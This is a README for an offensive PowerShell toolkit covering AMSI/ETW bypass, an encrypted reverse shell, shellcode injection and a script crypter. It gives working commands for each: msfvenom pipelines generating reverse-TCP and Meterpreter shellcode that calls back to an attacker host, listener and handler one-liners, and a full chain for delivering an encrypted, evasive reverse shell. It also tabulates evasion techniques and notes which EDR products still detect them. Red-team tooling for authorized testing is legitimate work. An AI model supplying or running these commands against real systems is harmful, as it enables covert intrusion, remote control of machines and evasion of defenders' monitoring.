# PowerShell Obfuscation Toolkit

Offensive PowerShell scripts with AMSI/ETW bypass and string obfuscation for authorized security testing, red team engagements, and security research.

## Requirements

| Component | Version | Notes |
|-----------|---------|-------|
| **Attacker** | Kali Linux / any Linux with Python 3 | Runs the listener |
| **Target** | Windows 10/11 with PowerShell 5.1+ | Built-in on modern Windows |
| **Network** | TCP connectivity on chosen port | Between attacker and target |

No additional dependencies — everything uses built-in .NET classes and Windows APIs.

## Scripts

| Script | Purpose |
|--------|---------|
| `Invoke-Stealth.ps1` | AMSI + ETW bypass — patches `AmsiScanBuffer` and `EtwEventWrite` in memory |
| `Invoke-Connect.ps1` | Encrypted reverse shell with XOR command channel and auto-reconnect |
| `Invoke-Load.ps1` | x64 shellcode injector — `VirtualAlloc` + `CreateThread` + `WaitForSingleObject` |
| `New-Crypt.ps1` | Script crypter — wraps any `.ps1` in AES-256+XOR encryption with self-decrypting wrapper |
| `Start-Listener.py` | Python listener that matches `Invoke-Connect`'s encrypted protocol |

---

## Usage

### 1. AMSI/ETW Bypass — `Invoke-Stealth.ps1`

Disables Windows Defender's in-memory scanning (AMSI) and event tracing (ETW) for the current PowerShell session. Run this before anything else.

```powershell
. .\Invoke-Stealth.ps1
Invoke-Stealth
```

**What it patches:**
- `AmsiScanBuffer` → returns `E_INVALIDARG` (Defender stops scanning scripts)
- `EtwEventWrite` → returns `STATUS_SUCCESS` (drops telemetry silently)
- Fallback: sets `amsiInitFailed` via reflection if memory patch fails

The other scripts auto-load this, so you only need to call it manually when running your own tools in the same session.

---

### 2. Encrypted Reverse Shell — `Invoke-Connect.ps1` + `Start-Listener.py`

Opens an encrypted command channel from target back to your machine. All traffic is XOR + Base64 encoded.

**Step 1 — Start listener (Kali):**
```bash
python3 Start-Listener.py -p 4444 -k 0xAA
```

**Step 2 — Connect from target (Windows):**
```powershell
. .\Invoke-Stealth.ps1
. .\Invoke-Connect.ps1
Invoke-Connect -IP 192.168.1.100 -Port 4444 -Key 0xAA
```

**Parameters:**

| Parameter | Default | Description |
|-----------|---------|-------------|
| `-IP` | *(required)* | Listener IP address |
| `-Port` | *(required)* | Listener port |
| `-Key` | `0xAA` | XOR key — must match on both sides |
| `-RetrySeconds` | `10` | Seconds between reconnect attempts |
| `-MaxRetries` | `0` | Max retries (`0` = infinite) |

**Listener options:**

| Flag | Default | Description |
|------|---------|-------------|
| `-p` | *(required)* | Listen port |
| `-k` | `0xAA` | XOR key |
| `-b` | `0.0.0.0` | Bind address |

**In the shell:**
- Type commands normally — they execute via `ScriptBlock` (full PowerShell, not just cmd)
- Type `exit` to kill the agent
- `Ctrl+C` to detach (agent keeps running and reconnects)
- If connection drops, the agent auto-reconnects

---

### 3. Shellcode Injection — `Invoke-Load.ps1`

Injects and executes x64 shellcode in the current process. Use for Meterpreter, Cobalt Strike beacons, or custom shellcode.

**Step 1 — Generate XOR-encoded shellcode (Kali):**
```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.1.100 LPORT=5555 -f raw | \
  python3 -c "import sys,base64; raw=sys.stdin.buffer.read(); print(base64.b64encode(bytes(b^0xAA for b in raw)).decode())"
```

**Step 2 — Inject on target (Windows):**
```powershell
. .\Invoke-Load.ps1
Invoke-Load -Bytes "<base64-output-from-above>" -XorKey 0xAA
```

**From a raw file:**
```powershell
Invoke-Load -File .\shellcode.bin
```

**Parameters:**

| Parameter | Default | Description |
|-----------|---------|-------------|
| `-Bytes` | — | Base64-encoded shellcode (XOR-encoded if `-XorKey` set) |
| `-File` | — | Path to raw shellcode file |
| `-XorKey` | `0` | Single-byte XOR key for decoding (`0` = no XOR) |

**How it works:**
1. Decodes shellcode (Base64 → XOR decode)
2. `VirtualAlloc` with RWX permissions
3. Copies shellcode to allocated memory
4. `CreateThread` pointing at shellcode
5. `WaitForSingleObject` — waits for execution to finish

---

### 4. Script Crypter — `New-Crypt.ps1`

Takes any `.ps1` file and wraps it in AES-256-CBC + XOR encryption. The output is a self-contained, self-decrypting script with:
- Embedded AMSI bypass (runs before decryption)
- Random variable names (different every time)
- No plaintext payload on disk

```powershell
. .\New-Crypt.ps1
New-Crypt -InputFile .\payload.ps1 -OutputFile .\payload_enc.ps1
```

**Run the encrypted output on target:**
```powershell
.\payload_enc.ps1
```

It decrypts itself in memory and executes — nothing written to disk in plaintext.

**Parameters:**

| Parameter | Default | Description |
|-----------|---------|-------------|
| `-InputFile` | *(required)* | Path to the `.ps1` to encrypt |
| `-OutputFile` | *(required)* | Path for encrypted output |
| `-XorKey` | random | Outer XOR key (0-255) |

**Encryption layers:**
1. AES-256-CBC with random key + IV (via `RNGCryptoServiceProvider`)
2. XOR layer on the AES ciphertext
3. Base64 encoding for transport

---

## Common Workflows

### Get a reverse shell
```bash
# Kali
python3 Start-Listener.py -p 4444
```
```powershell
# Target
. .\Invoke-Connect.ps1
Invoke-Connect -IP <kali-ip> -Port 4444
```

### Run Meterpreter via shellcode injection
```bash
# Kali — generate + encode
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<kali-ip> LPORT=5555 -f raw | \
  python3 -c "import sys,base64; raw=sys.stdin.buffer.read(); print(base64.b64encode(bytes(b^0xAA for b in raw)).decode())"

# Start handler
msfconsole -x "use exploit/multi/handler; set payload windows/x64/meterpreter/reverse_tcp; set LHOST <kali-ip>; set LPORT 5555; run"
```
```powershell
# Target
. .\Invoke-Load.ps1
Invoke-Load -Bytes "<encoded-shellcode>" -XorKey 0xAA
```

### Encrypt a payload for delivery
```powershell
# Wrap the reverse shell script
. .\New-Crypt.ps1
New-Crypt -InputFile .\Invoke-Connect.ps1 -OutputFile .\update.ps1
# Deliver update.ps1 — looks like random Base64 data
```

### Full chain: encrypted + evasive reverse shell
```powershell
# 1. Create a launcher script
Set-Content -Path launcher.ps1 -Value @'
. .\Invoke-Stealth.ps1
. .\Invoke-Connect.ps1
Invoke-Connect -IP 192.168.1.100 -Port 4444 -Key 0xAA
'@

# 2. Encrypt it
. .\New-Crypt.ps1
New-Crypt -InputFile .\launcher.ps1 -OutputFile .\launcher_enc.ps1

# 3. Deliver and run launcher_enc.ps1 on target
```

---

## Evasion Techniques

| Technique | Implementation | Defeats |
|-----------|---------------|---------|
| **AMSI bypass** | Patches `AmsiScanBuffer` → `E_INVALIDARG` + `amsiInitFailed` fallback | Script-based AV scanning |
| **ETW bypass** | Patches `EtwEventWrite` → `STATUS_SUCCESS` | Telemetry and logging |
| **String obfuscation** | All API names/types stored as XOR byte arrays, decoded at runtime | Static string signatures |
| **Random names** | `Add-Type` namespaces, class names, variables randomized per execution | Behavioral pattern matching |
| **Encrypted channel** | XOR + Base64 on all reverse shell I/O | Network traffic inspection |
| **Layered encryption** | AES-256-CBC + XOR with random keys per crypted script | Static payload analysis |
| **No disk artifacts** | Crypter decrypts in memory, executes via `ScriptBlock` | On-disk scanning |

### What can still catch you

- **Static on-disk scan** before PowerShell executes — use `New-Crypt.ps1` to avoid this
- **Kernel-level EDR** (CrowdStrike, SentinelOne) hooking `NtAllocateVirtualMemory` — the shellcode injector allocates RWX memory which advanced EDR flags
- **Network signatures** if the XOR key is known — use a non-default key

---

## Disclaimer

For authorized security testing, red team engagements, and educational purposes only. Unauthorized use against systems you do not own or have explicit permission to test is illegal.
